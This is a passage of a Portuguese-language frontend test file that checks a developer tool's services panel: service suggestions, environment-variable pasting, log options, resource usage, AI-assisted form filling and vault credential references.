  vi.mocked(api.serviceProfiles).mockResolvedValue(choices.map(([id, label]) => ({
    id, label, log_lines: [], stack_frame: null,
  })));
  vi.mocked(api.serviceSuggestions).mockResolvedValue(choices.map(([profile, , name, command, cwd, source]) => ({
    profile, name, command, cwd, source: cwd + "/" + source, env: {},
  })));
  renderApp();
  const dialog = await openNewDialog();
  expect(await dialog.findByRole("group", { name: "Execução" })).toBeTruthy();
  expect(await dialog.findByText("Node.js")).toBeTruthy();
  expect(dialog.getByText("Python")).toBeTruthy();
  expect(dialog.getByText("Go")).toBeTruthy();
  fireEvent.click(dialog.getByRole("button", { name: /^Usar API Python/ }));
  expect(field(dialog, "Comando").value).toContain("uvicorn main:app");
  fireEvent.click(dialog.getByRole("button", { name: /^Usar API Go/ }));
  expect(field(dialog, "Pasta").value).toBe("backend");
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(create).toHaveBeenCalledWith("p1", expect.objectContaining({
    name: "API Go", command: "go run ./cmd/api", cwd: "backend",
  })));
});

test("o erro de campo obrigatório só aparece depois de tentar salvar e diz o que falta", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" })]);
  const create = vi.spyOn(api, "createService");
  renderApp();
  const dialog = await openNewDialog();
  await waitFor(() => expect(field(dialog, "Nome").value).toBe("loja"));
  expect(dialog.queryByRole("alert")).toBeNull();
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  expect((await dialog.findByRole("alert")).textContent).toBe("Preencha o comando.");
  {
    const result = await agent.act({ steps: [{ ref: "Nome", action: "setValue", args: [""] }] });
    expect(result.ok, result.error?.message).toBe(true);
  }
  expect(dialog.getByRole("alert").textContent).toBe("Preencha o nome e o comando.");
  expect(create).not.toHaveBeenCalled();
});

test("colar uma lista de variáveis: conta antes de aplicar, mescla e deixa de fora os nomes inválidos", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped", env: { DB_USER: "velho" } })]);
  const update = vi.spyOn(api, "updateService").mockResolvedValue(service({}));
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Opções de API" }));
  fireEvent.click(await screen.findByRole("menuitem", { name: "Editar" }));
  const dialog = within(await screen.findByRole("dialog", { name: "Editar API" }));
  // Valores mascarados por padrão, com botão por linha.
  const value = dialog.getByLabelText("Valor 1") as HTMLInputElement;
  expect(value.type).toBe("password");
  fireEvent.click(dialog.getByRole("button", { name: "Revelar a linha 1" }));
  expect(value.type).toBe("text");
  expect(dialog.getByText(/texto puro no banco do daemon/)).toBeTruthy();

  fireEvent.click(dialog.getByRole("button", { name: "Colar lista" }));
  const jdbc = "jdbc:sqlserver://h:1433;databaseName=x;encrypt=true";
  {
    const result = await agent.act({
      steps: [{ ref: "Variáveis para colar", action: "setValue", args: [`DB_URL=${jdbc};DB_USER=sa;VAZIO=;`] }],
    });
    expect(result.ok, result.error?.message).toBe(true);
  }
  // Numa linha só, o ; da URL JDBC fica no valor (só separa antes de um nome em MAIÚSCULAS).
  expect(dialog.getByText(/3 variáveis reconhecidas/)).toBeTruthy();
  {
    const result = await agent.act({
      steps: [{ ref: "Variáveis para colar", action: "setValue", args: [`DB_URL=${jdbc}\nDB_USER=sa\n1X=y\nVAZIO=`] }],
    });
    expect(result.ok, result.error?.message).toBe(true);
  }
  expect(dialog.getByText(/3 variáveis reconhecidas/)).toBeTruthy();
  expect(dialog.getByText(/Ficaram de fora \(nome inválido\): 1X/)).toBeTruthy();
  fireEvent.click(dialog.getByRole("button", { name: "Aplicar" }));

  // Colar vários pares direto no nome de uma linha nova faz o mesmo.
  fireEvent.click(dialog.getByRole("button", { name: "Adicionar variável" }));
  const name = dialog.getByRole("textbox", { name: "Variável 4" });
  fireEvent.paste(name, { clipboardData: { getData: () => "PORTA=8080\nVAZIO=agora" } });

  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(update).toHaveBeenCalled());
  expect(update.mock.calls[0][1].env).toEqual({ DB_USER: "sa", DB_URL: jdbc, VAZIO: "agora", PORTA: "8080" });
});

test("preparando aparece com texto próprio, conta como processo vivo e o menu roda só a preparação", async () => {
  const prepare = { command: "mvn -q generate-sources", cwd: "", every_start: true };
  vi.spyOn(api, "services").mockResolvedValue([
    service({ status: "preparing", pid: 7, started_at: new Date().toISOString(), prepare }),
    service({ id: "s2", name: "Worker", status: "stopped", prepare }),
  ]);
  const run = vi.spyOn(api, "prepareService").mockResolvedValue(service({ id: "s2", name: "Worker", status: "preparing", pid: 9, prepare }));
  renderApp();
  const win = await panel();
  const group = within(await win.findByRole("region", { name: "loja" }));
  expect((await group.findByRole("button", { name: /^API/ })).textContent).toMatch(/Preparando · no ar há .* · PID 7/);
  expect(group.getByRole("button", { name: "Parar API" })).toHaveProperty("disabled", false);
  expect(group.queryByRole("button", { name: "Rodar API" })).toBeNull();

  fireEvent.click(group.getByRole("button", { name: "Opções de API" }));
  expect((await screen.findByRole("menuitem", { name: "Rodar só a preparação" })).getAttribute("aria-disabled")).toBe("true");
  fireEvent.keyDown(document.activeElement ?? document.body, { key: "Escape" });

  fireEvent.click(group.getByRole("button", { name: "Opções de Worker" }));
  const items = await screen.findAllByRole("menuitem", { name: "Rodar só a preparação" });
  fireEvent.click(items[items.length - 1]);
  await waitFor(() => expect(run).toHaveBeenCalledWith("s2"));
});

test("o + do grupo abre o novo serviço no projeto do grupo", async () => {
  const outro = { id: "p2", name: "outro", path: "/projetos/outro", created_at: "2026-11-24T00:00:00Z" };
  vi.mocked(api.projects).mockResolvedValue([project, outro]);
  vi.spyOn(api, "services").mockResolvedValue([service({}), service({ id: "s2", project_id: "p2", name: "Web" })]);
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Novo serviço em outro" }));
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  await waitFor(() => expect(api.serviceSuggestions).toHaveBeenCalledWith("p2"));
  await waitFor(() => expect(field(dialog, "Nome").value).toBe("outro"));
});

test("o botão de log compacto muda a preferência e refaz o log; sem cores nem compacto, os bytes vão direto", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "running", pid: 7, started_at: "2026-11-27T11:00:00Z" })]);
  renderApp();
  const win = await panel();
  const log = await win.findByRole("img", { name: "Log de API" });
  // Padrão: cores ligadas, compacto desligado.
  expect(log.getAttribute("data-transform")).toBe("on");
  const toggle = win.getByRole("button", { name: "Log compacto" });
  expect(toggle.getAttribute("aria-pressed")).toBe("false");
  const before = log.getAttribute("data-run-key");

  fireEvent.click(toggle);
  await waitFor(() => expect(win.getByRole("button", { name: "Log compacto" }).getAttribute("aria-pressed")).toBe("true"));
  expect(loadUserSettings().serviceLogCompact).toBe(true);
  // A chave da tela muda: ela reconecta e recebe o scrollback na forma nova.
  expect(win.getByRole("img", { name: "Log de API" }).getAttribute("data-run-key")).not.toBe(before);

  fireEvent.click(win.getByRole("button", { name: "Log compacto" }));
  await waitFor(() => expect(loadUserSettings().serviceLogCompact).toBe(false));
});

test("com as cores e o compacto desligados nas preferências, o log não passa pelo formatador", async () => {
  localStorage.setItem("av.settings", JSON.stringify({ language: "pt-BR", serviceLogColors: false, serviceLogCompact: false }));
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "running", pid: 7, started_at: "2026-11-27T11:00:00Z" })]);
  renderApp();
  const win = await panel();
  expect((await win.findByRole("img", { name: "Log de API" })).getAttribute("data-transform")).toBe("off");
  // O compacto sozinho também formata (sem cor).
  fireEvent.click(win.getByRole("button", { name: "Log compacto" }));
  await waitFor(() => expect(win.getByRole("img", { name: "Log de API" }).getAttribute("data-transform")).toBe("on"));
});

test("a lista de serviços recolhe para o log ocupar a janela, e a escolha fica guardada", async () => {
  vi.spyOn(api, "services").mockResolvedValue([
    service({ id: "s1", name: "API", status: "running", pid: 4242, started_at: new Date().toISOString() }),
  ]);
  renderApp();
  const win = await panel();
  expect(await win.findByRole("navigation", { name: "Serviços por projeto" })).toBeTruthy();
  // O xterm acompanha o fim sozinho: sem rolar para cima, não há para onde voltar.
  expect((win.getByRole("button", { name: "Ir para o fim do log" }) as HTMLButtonElement).disabled).toBe(true);

  fireEvent.click(win.getByRole("button", { name: "Recolher a lista de serviços" }));
  expect(win.queryByRole("navigation", { name: "Serviços por projeto" })).toBeNull();
  expect(win.getByRole("img", { name: "Log de API" })).toBeTruthy();
  await waitFor(() => expect(JSON.parse(localStorage.getItem("av.services.list")!)).toBe(false));

  fireEvent.click(win.getByRole("button", { name: "Mostrar a lista de serviços" }));
  expect(win.getByRole("navigation", { name: "Serviços por projeto" })).toBeTruthy();
});

test("a linha do serviço com processo mostra memória e CPU; sem CPU medida, só a memória", async () => {
  vi.spyOn(api, "services").mockResolvedValue([
    service({ id: "s1", name: "API", status: "running", pid: 4242, started_at: new Date(Date.now() - 65_000).toISOString() }),
    service({ id: "s2", name: "Front", status: "starting", pid: 77, started_at: new Date().toISOString() }),
    service({ id: "s3", name: "Worker", status: "stopped" }),
  ]);
  vi.spyOn(api, "resourceUsage").mockResolvedValue({
    daemon: { rss_bytes: 130_000_000, cpu_percent: 1 },
    services: {
      s1: { rss_bytes: 912_000_000, cpu_percent: 2.46, processes: 3 },
      s2: { rss_bytes: 1_500_000, cpu_percent: null, processes: 1 },
    },
    sampled_at: "2026-11-27T12:00:00Z",
  });
  renderApp();
  const group = within(await (await panel()).findByRole("region", { name: "loja" }));
  const api1 = group.getByRole("button", { name: /^API/ });
  await waitFor(() => expect(api1.textContent).toMatch(/Rodando · no ar há 1 min \d+ s · 912\sMB · CPU 2,5% · PID 4242/));
  expect(group.getByRole("button", { name: /^Front/ }).textContent).toMatch(/1,5\sMB · PID 77$/);
  expect(group.getByRole("button", { name: /^Worker/ }).textContent).not.toMatch(/MB/);
});

test("com o consumo dos serviços desligado, a janela não pede /usage", async () => {
  localStorage.setItem("av.settings", JSON.stringify({ language: "pt-BR", serviceUsage: false }));
  vi.spyOn(api, "services").mockResolvedValue([
    service({ id: "s1", name: "API", status: "running", pid: 4242, started_at: new Date().toISOString() }),
  ]);
  const usage = vi.spyOn(api, "resourceUsage");
  renderApp();
  const group = within(await (await panel()).findByRole("region", { name: "loja" }));
  expect(group.getByRole("button", { name: /^API/ }).textContent).toMatch(/PID 4242/);
  expect(group.getByRole("button", { name: /^API/ }).textContent).not.toMatch(/CPU/);
  expect(usage).not.toHaveBeenCalled();
});

test("configurar com IA: pede ao agent escolhido com o formulário atual e só preenche ao aplicar", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  vi.spyOn(api, "agents").mockResolvedValue([{ kind: "codex", label: "Codex", binary: "codex", path: "/bin/codex", available: true }]);
  vi.spyOn(api, "models").mockResolvedValue([]);
  vi.spyOn(api, "jobs").mockResolvedValue([]);
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9", name: "Pedidos" }));
  const assist = vi.spyOn(api, "assistService").mockResolvedValue({
    id: "j1", kind: "services.assist", target: "p1", subject: "loja", status: "done", started_at: "2026-12-01T10:00:00Z",
    cancellable: true, cancel_requested: false, cost_usd: 0.04,
    result: {
      input: { name: "Pedidos", command: "./mvnw spring-boot:run", cwd: "order", env: { JAVA_HOME: "/opt/jdk8" }, env_file: null, health_url: null, prepare: null },
      notes: ["O projeto pede o JDK 8, que está em /opt/jdk8."],
    },
  });
  renderApp();
  const win = await panel();
  const trigger = await win.findByRole("button", { name: "Comando manual" });
  await waitFor(() => expect(trigger).toHaveProperty("disabled", false));
  fireEvent.click(trigger);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  await waitFor(() => expect((dialog.getByRole("textbox", { name: "Nome" }) as HTMLInputElement).value).toBe("loja"));
  {
    const result = await agent.act({ steps: [{ ref: "Comando", action: "setValue", args: ["mvn exec:java"] }] });
    expect(result.ok, result.error?.message).toBe(true);
  }
  const assistant = within(dialog.getByRole("region", { name: "Configurar com IA" }));
  fireEvent.click(await assistant.findByRole("button", { name: "Pedir à IA" }));
  await waitFor(() => expect(assist).toHaveBeenCalled());
  expect(assist.mock.calls[0]).toEqual(["p1", expect.objectContaining({
    agent: "codex", current: expect.objectContaining({ name: "loja", command: "mvn exec:java" }), language: "pt-BR",
  })]);
  expect(await assistant.findByText("O projeto pede o JDK 8, que está em /opt/jdk8.")).toBeTruthy();
  // Até aplicar, o formulário continua com o que o usuário escreveu.
  expect((dialog.getByRole("textbox", { name: "Comando" }) as HTMLTextAreaElement).value).toBe("mvn exec:java");

  fireEvent.click(assistant.getByRole("button", { name: "Preencher o formulário" }));
  expect((dialog.getByRole("textbox", { name: "Comando" }) as HTMLTextAreaElement).value).toBe("./mvnw spring-boot:run");
  expect(assistant.getByText(/Preenchido pela IA/)).toBeTruthy();
  expect(create).not.toHaveBeenCalled();
  fireEvent.click(dialog.getByRole("button", { name: "Salvar" }));
  await waitFor(() => expect(create).toHaveBeenCalled());
  expect(create.mock.calls[0]).toEqual([
    "p1",
    { name: "Pedidos", command: "./mvnw spring-boot:run", cwd: "order", env: { JAVA_HOME: "/opt/jdk8" }, env_file: null, health_url: null, prepare: null },
  ]);
});

test("o serviço que uma conversa subiu mostra quem foi e leva a ela", async () => {
  const chatId = "c0ffee00-2222-3333-4444-555555555555";
  vi.spyOn(api, "services").mockResolvedValue([
    service({ status: "ready", pid: 7, port: 8080, started_at: "2026-11-27T10:00:00Z", started_by: chatId }),
  ]);
  vi.spyOn(api, "task").mockResolvedValue({
    ...taskDefaults, id: chatId, agent: "claude_code", prompt: "Sobe a API e confere o login", cwd: project.path, role: null, model: null,
    autonomy: "full", status: "running", created_at: "2026-11-27T10:00:00Z", started_at: null, finished_at: null, exit_code: null,
    session_id: null, cost_usd: null, summary: null, retry_of: null, turns: 1, chat: true,
  });
  vi.spyOn(api, "events").mockResolvedValue([]);
  renderApp();
  const button = await (await panel()).findByRole("button", { name: /Iniciado por Sobe a API e confere o login/ });
  await waitFor(() => expect((button as HTMLButtonElement).disabled).toBe(false));
  fireEvent.click(button);
  expect(await screen.findByRole("complementary", { name: "Detalhes da conversa" })).toBeTruthy();
});

test("o clique direito opera o serviço da linha sem mudar o log escolhido", async () => {
  const worker = service({ id: "s2", name: "Worker", status: "running", pid: 7 });
  vi.spyOn(api, "services").mockResolvedValue([service({ status: "stopped" }), worker]);
  const stop = vi.spyOn(api, "stopService").mockResolvedValue({ ...worker, status: "stopped", pid: null });
  renderApp();
  const win = await panel();
  fireEvent.contextMenu(await win.findByRole("button", { name: "Parar Worker" }));
  fireEvent.click(await screen.findByRole("menuitem", { name: "Parar" }));
  await waitFor(() => expect(stop).toHaveBeenCalledWith("s2"));
});

test("uma ação aberta antes da remoção da linha não opera o serviço selecionado", async () => {
  const selected = service({ status: "running", pid: 7 });
  const worker = service({ id: "s2", name: "Worker", status: "running", pid: 8 });
  vi.spyOn(api, "services").mockResolvedValue([selected, worker]);
  const stop = vi.spyOn(api, "stopService");
  const client = renderApp();
  const win = await panel();
  await win.findByRole("button", { name: "Parar Worker" });
  const action = resolveAction("services.stop", { kind: "service", id: "s2" }, "menu")!;
  expect(action.disabled).toBe(false);
  act(() => { client.setQueryData(SERVICES_KEY, [selected]); });
  await waitFor(() => expect(win.queryByRole("button", { name: "Parar Worker" })).toBeNull());
  expect(action.run()).toBe(false);
  expect(stop).not.toHaveBeenCalled();
});

test("num espaço de trabalho, sobe e para juntos os serviços do front e do back", async () => {
  const id = "11111111-1111-4111-8111-111111111111";
  localStorage.setItem("av.sidebar", JSON.stringify({ scope: `workspace:${id}` }));
  resetSidebarState();
  vi.spyOn(api, "projects").mockResolvedValue([
    { ...project, id: "back", name: "back" }, { ...project, id: "front", name: "front", path: "/projetos/front" },
    { ...project, id: "outro", name: "outro", path: "/projetos/outro" },
  ]);
  vi.spyOn(api, "workspaces").mockResolvedValue([{ id, name: "Loja", instructions: "", defaults: {}, connections: [], skills: [],
    shared_folders: false, paused: false, projects: ["back", "front"], primary_for: [], revision: 1 }]);
  vi.spyOn(api, "services").mockResolvedValue([
    service({ id: "s1", project_id: "back", name: "API" }),
    service({ id: "s2", project_id: "front", name: "Web" }),
    service({ id: "s3", project_id: "back", name: "Fila", status: "running", pid: 9 }),
    service({ id: "s4", project_id: "outro", name: "Alheio" }),
  ]);
  const start = vi.spyOn(api, "startService").mockImplementation(async (s) => {
    if (s === "s1") throw new ApiError("porta em uso", 409);
    return service({ id: s, status: "running" });
  });
  const stop = vi.spyOn(api, "stopService").mockResolvedValue(service({ id: "s3" }));
  renderApp();
  const services = await panel();
  await services.findByText("Web");
  expect(services.queryByText("Alheio")).toBeNull();

  fireEvent.click(services.getByRole("button", { name: "Subir todos (2)" }));
  await waitFor(() => expect(start.mock.calls.map(([s]) => s)).toEqual(["s1", "s2"]));
  // A falha de um não impede o outro, e aparece no serviço dela.
  expect((await services.findByRole("alert")).textContent).toContain("porta em uso");
  fireEvent.click(services.getByRole("button", { name: "Parar todos (1)" }));
  await waitFor(() => expect(stop.mock.calls.map(([s]) => s)).toEqual(["s3"]));
  localStorage.clear();
  resetSidebarState();
});

test("o serviço envia só a referência do cofre e exige nova confirmação ao mudar o comando", async () => {
  vi.spyOn(api, "services").mockResolvedValue([]);
  vi.spyOn(api, "vault").mockResolvedValue({
    secrets: [{ name: "jira", defined: true, created_at: null, used_by: [] }], keyring: true, missing: [],
  });
  const create = vi.spyOn(api, "createService").mockResolvedValue(service({ id: "s9" }));
  renderApp();
  const win = await panel();
  const trigger = await win.findByRole("button", { name: "Comando manual" });
  await waitFor(() => expect(trigger).toHaveProperty("disabled", false));
  fireEvent.click(trigger);
  const dialog = within(await screen.findByRole("dialog", { name: "Novo serviço" }));
  const command = dialog.getByLabelText("Comando");
  fireEvent.input(command, { target: { value: "pnpm dev" } });
  fireEvent.click(dialog.getByRole("button", { name: "Adicionar credencial do cofre" }));
  fireEvent.input(dialog.getByLabelText("Variável 1"), { target: { value: "JIRA_TOKEN" } });
  fireEvent.click(await dialog.findByRole("combobox", { name: "Segredo do cofre" }));
  fireEvent.click(await screen.findByRole("option", { name: "jira" }));
  const consent = dialog.getByRole("checkbox", { name: /Autorizo a preparação/ });
  fireEvent.click(consent);
  fireEvent.input(command, { target: { value: "pnpm start" } });
  const save = dialog.getByRole("button", { name: "Salvar" });
  expect(save).toHaveProperty("disabled", true);
  fireEvent.click(consent);
  fireEvent.click(save);
  await waitFor(() => expect(create).toHaveBeenCalledWith("p1", expect.objectContaining({ env: {}, vault_env: { JIRA_TOKEN: "jira" } })));
});

test("a lista, o seletor e o projeto padrão seguem as pastas dos projetos", async () => {
  vi.spyOn(api, "projects").mockResolvedValue([
    { ...project, id: "tudo", name: "Documentos", path: "/d" },
    { ...project, id: "back", name: "back", path: "/d/empresa/loja/back" },
    { ...project, id: "front", name: "front", path: "/d/empresa/loja/front" },
    { ...project, id: "site", name: "site", path: "/d/pessoal/site" },
  ]);
  vi.spyOn(api, "services").mockResolvedValue([service({ id: "s1", project_id: "back", name: "API" })]);
  renderApp();
  const win = await panel();
  const folder = within(await win.findByRole("region", { name: "Pasta empresa / loja" }));
  expect(folder.getByText("API")).toBeTruthy();
  expect(win.queryByRole("region", { name: "Pasta pessoal" })).toBeNull();

  fireEvent.click(win.getByRole("button", { name: "Sugestões (0)" }));
  fireEvent.click(await win.findByRole("combobox", { name: "Sugestões para" }));
  const group = within(await screen.findByRole("group", { name: "empresa / loja" }));
  expect(group.getAllByRole("option").map((o) => o.textContent)).toEqual(["back", "front"]);
  fireEvent.click(within(screen.getByRole("group", { name: "pessoal" })).getByRole("option", { name: "site" }));
  await waitFor(() => expect(api.serviceSuggestions).toHaveBeenCalledWith("site"));
});

test("sem serviços, as sugestões começam num projeto, não na pasta que guarda todos", async () => {
  vi.spyOn(api, "projects").mockResolvedValue([
    { ...project, id: "tudo", name: "Documentos", path: "/d" }, { ...project, id: "site", name: "site", path: "/d/site" },
  ]);
  vi.spyOn(api, "services").mockResolvedValue([]);
  renderApp();
  await panel();
  await waitFor(() => expect(api.serviceSuggestions).toHaveBeenCalledWith("site"));
  expect(api.serviceSuggestions).not.toHaveBeenCalledWith("tudo");
});

test("a falha de um serviço aparece mesmo quando outro foi iniciado em seguida", async () => {
  vi.spyOn(api, "services").mockResolvedValue([service({}), service({ id: "s2", name: "Web" })]);
  let fail: (e: Error) => void = () => {};
  const start = vi.spyOn(api, "startService").mockImplementation((id) =>
    id === "s1" ? new Promise((_, reject) => { fail = reject; }) : Promise.resolve(service({ id: "s2", name: "Web", status: "running", pid: 9 })));
  renderApp();
  const win = await panel();
  fireEvent.click(await win.findByRole("button", { name: "Rodar API" }));
  fireEvent.click(win.getByRole("button", { name: "Rodar Web" }));
  await waitFor(() => expect(start).toHaveBeenCalledTimes(2));
  await act(async () => fail(new ApiError("porta em uso", 400)));
  fireEvent.click(win.getByRole("button", { name: /^API/ }));
  expect((await win.findByRole("alert")).textContent).toContain("porta em uso");
});

test("o serviço proposto só fica Cadastrado quando o que o agent propôs está salvo", async () => {
  await i18n.changeLanguage("pt-BR");
  const saved = service({ command: "pnpm start", env: { NODE_ENV: "dev" }, vault_env: { TOKEN: "api/token" }, health_url: "http://localhost:3000/ok" });
  vi.spyOn(api, "services").mockResolvedValue([saved]);
  const base = { name: "API", command: "pnpm start", cwd: "api", env: {} };
  const router = createAppRouter(createMemoryHistory());
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  const show = (draft: Partial<ServiceInput>) => (
    <QueryClientProvider client={client}>
      <RouterContextProvider router={router}>
        <ServiceProposal cwd={project.path} proposal={{ service: { ...base, ...draft }, existing: true, created: false, project: null, envKept: [], notes: null }} />
      </RouterContextProvider>
    </QueryClientProvider>
  );
  const view = render(show({}));
  expect(await screen.findByText("Cadastrado")).toBeTruthy();
  // O valor é do usuário (ou do cofre): basta a variável existir.
  view.rerender(show({ env: { NODE_ENV: "prod", TOKEN: "troque" }, health_url: "http://localhost:3000/ok" }));
  expect(screen.getByText("Cadastrado")).toBeTruthy();
  for (const change of [
    { env: { PORT: "4000" } },
    { env_file: ".env.local" },
    { health_url: "http://localhost:4000/ok" },
    { prepare: { command: "pnpm build", cwd: "", every_start: true } },
  ]) {
    view.rerender(show(change));
    expect(screen.queryByText("Cadastrado"), JSON.stringify(change)).toBeNull();
    expect(screen.getByRole("button", { name: "Revisar a mudança" })).toBeTruthy();
  }
});

test("na tela de um projeto sem escolha, o espaço de trabalho não esconde os serviços dos outros", async () => {
  const id = "22222222-2222-4222-8222-222222222222";
  localStorage.setItem("av.sidebar", JSON.stringify({ scope: `workspace:${id}` }));
  resetSidebarState();
  vi.spyOn(api, "workspaces").mockResolvedValue([{ id, name: "Loja", instructions: "", defaults: {}, connections: [], skills: [],
    shared_folders: false, paused: false, projects: ["p1"], primary_for: [], revision: 1 }]);
  vi.spyOn(api, "projects").mockResolvedValue([project, { ...project, id: "p2", name: "api", path: "/projetos/api" }]);
  vi.spyOn(api, "services").mockResolvedValue([service({ id: "s2", project_id: "p2", name: "Rest" })]);
  renderApp("/projects/p1");
  const view = await panel();
  expect(await view.findByRole("navigation", { name: "Serviços por projeto" })).toBeTruthy();
  expect(view.getAllByText("Rest").length).toBeGreaterThan(0);
  localStorage.clear();
  resetSidebarState();
});

test("na tela de um projeto, a janela mostra os serviços escolhidos para ele, de qualquer projeto", async () => {
  vi.spyOn(api, "projects").mockResolvedValue([project, { ...project, id: "p2", name: "api", path: "/projetos/api" }]);
  vi.spyOn(api, "services").mockResolvedValue([service({}), service({ id: "s2", project_id: "p2", name: "Rest" })]);
  vi.spyOn(api, "servicePrefs").mockResolvedValue({ p1: { shown: ["s2"], create: true } });
  const set = vi.spyOn(api, "setServicePrefs").mockImplementation(async (id, prefs) => ({ [id]: prefs }));
  renderApp("/projects/p1");
  const view = await panel();
  const choose = await view.findByRole("button", { name: "Escolher os serviços de loja" });
  await waitFor(() => expect(choose.textContent).toContain("1 de 2"));
  const list = within(view.getByRole("navigation", { name: "Serviços por projeto" }));
  expect(list.queryByText("API")).toBeNull();
  expect(list.getByText("Rest")).toBeTruthy();
  fireEvent.click(choose);
  const dialog = within(await screen.findByRole("dialog"));
  fireEvent.click(await dialog.findByRole("checkbox", { name: "API loja" }));
  await waitFor(() => expect(set).toHaveBeenLastCalledWith("p1", { shown: ["s2", "s1"], create: true }));
  expect(await list.findByText("API")).toBeTruthy();
});

test("uma releitura que falha não troca a janela pelo erro: a lista já carregada continua", async () => {
  const list = vi.spyOn(api, "services").mockResolvedValue([service({})]);
  const client = renderApp();
  const services = await panel();
  expect(await services.findByRole("heading", { name: "loja" })).toBeTruthy();
  list.mockRejectedValue(new Error("daemon reiniciando"));
  await act(async () => { await client.invalidateQueries({ queryKey: SERVICES_KEY }); });
  expect(client.getQueryState(SERVICES_KEY)?.status).toBe("error");
  // O Query avisa as telas num próximo ciclo.
  await act(() => new Promise((resolve) => setTimeout(resolve, 20)));
  expect(services.queryByRole("alert")).toBeNull();
  expect(services.getByRole("heading", { name: "loja" })).toBeTruthy();
});
